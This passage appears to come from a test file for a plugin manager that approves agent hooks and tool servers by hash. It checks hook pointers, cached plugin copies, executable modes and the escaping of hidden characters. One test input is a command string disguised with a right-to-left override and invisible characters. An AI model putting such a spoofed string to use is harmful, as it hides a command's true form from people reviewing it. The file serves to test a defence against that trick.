      PostToolUse: [{ matcher: "Edit|Write", hooks: [{ type: "command", command: `<node> "$PLUGIN_ROOT"/parts/${alias}/hooks/format.js`, commandWindows: `& '<node>' ($env:PLUGIN_ROOT + '/parts/${alias}' + '/hooks/format.js')` }] }],
      PreToolUse: [{ matcher: "Bash", hooks: [{ type: "command", command: `"$PLUGIN_ROOT"/parts/${alias}/hooks/guard.sh`, commandWindows: `& ($env:PLUGIN_ROOT + '/parts/${alias}' + '/hooks/guard.sh')` }] }],
    },
  });
  assert.equal(json(".codex-plugin/plugin.json").hooks, "./hooks/codex-hooks.json");
  engine.denyPart(format.id);
  engine.denyPart(guard.id);
  assert.equal(json("hooks/codex-hooks.json"), null);
  assert.equal(json(".codex-plugin/plugin.json").hooks, undefined, "Codex reads hooks/hooks.json when no file is named, so the pointer goes with the file");
});

// A yes covers one hook or tool server: an edit to another entry in the same config file leaves it standing. (A script
// brings the folder it sits in, so a config file beside a script is part of that script's hash.)
test("editing one entry of a shared tool server config keeps the yes of the others", (t) => {
  const { homes, engine, pack, servers, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const notes = byLabel("tool server notes");
  engine.allowPart(notes.id, notes.hash);
  const config = path.join(homes.packdeck, "library", "toolkit", "files", ".mcp.json");
  const before = fs.readFileSync(config, "utf8");
  fs.writeFileSync(config, before.replace("@modelcontextprotocol/server-github", "@modelcontextprotocol/server-github@2"));
  assert.notEqual(fs.readFileSync(config, "utf8"), before);
  engine.on("Work");
  assert.equal(byLabel("tool server notes").status, "allowed");
  assert.equal(byLabel("tool server notes").hash, notes.hash);
  assert.deepEqual(Object.keys(servers()), ["notes"]);
});

// A copy whose list of parts is missing or cannot be read is named, since nothing shows its parts were agreed to.
test("an agent copy with hook files but no readable list of parts is named", (t) => {
  const { homes, engine, pack, plugin, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  engine.allowPart(format.id, format.hash);
  const unlisted = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work", "1.0.0");
  fs.cpSync(plugin, unlisted, { recursive: true });
  fs.rmSync(path.join(unlisted, ".packdeck-parts.json"));
  const unreadable = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work", "1.0.1");
  fs.cpSync(plugin, unreadable, { recursive: true });
  fs.writeFileSync(path.join(unreadable, ".packdeck-parts.json"), "{\"parts\": [\"format\"]}\n");
  const effects = engine.on("Work").effects;
  assert.ok(effects.includes(`unlisted hooks or tool servers is still in ${unlisted}; remove that copy or reinstall the plugin there to take it out`));
  assert.ok(effects.includes(`unreadable list of hooks and tool servers is still in ${unreadable}; remove that copy or reinstall the plugin there to take it out`));
});

// macOS and Linux decide whether a script run directly can start from its executable mode; the written copy keeps it,
// and a script not marked executable is refused rather than switched on to fail.
test("a hook script run directly keeps its executable mode and one without it is refused", { skip: process.platform === "win32" && "Windows has no executable mode" }, (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  fs.chmodSync(path.join(source, "hooks", "guard.sh"), 0o755);
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const guardOf = () => (engine.parts() as Part[]).find((part) => part.command === "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh")! as Part & { id: string; hash: string };
  engine.allowPart(guardOf().id, guardOf().hash);
  const written = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work", "parts", alias, "hooks", "guard.sh");
  assert.equal(fs.statSync(written).mode & 0o777, 0o755);

  fs.chmodSync(path.join(homes.packdeck, "library", "toolkit", "files", "hooks", "guard.sh"), 0o644);
  engine.on("Work");
  assert.equal(guardOf().status, "refused");
  assert.equal(guardOf().refused, "it runs hooks/guard.sh directly, which is not marked executable");
  assert.ok(!fs.existsSync(written));
});

test("a pack's words are shown with control, direction and invisible characters escaped", () => {
  assert.equal(literal("node ./run.js‮\u0007sj.nur​\n"), "node ./run.js\\u{202e}\\u{7}sj.nur\\u{200b}\\u{a}");
  assert.equal(literal("node ${CLAUDE_PLUGIN_ROOT}/servers/notes.js"), "node ${CLAUDE_PLUGIN_ROOT}/servers/notes.js");
});
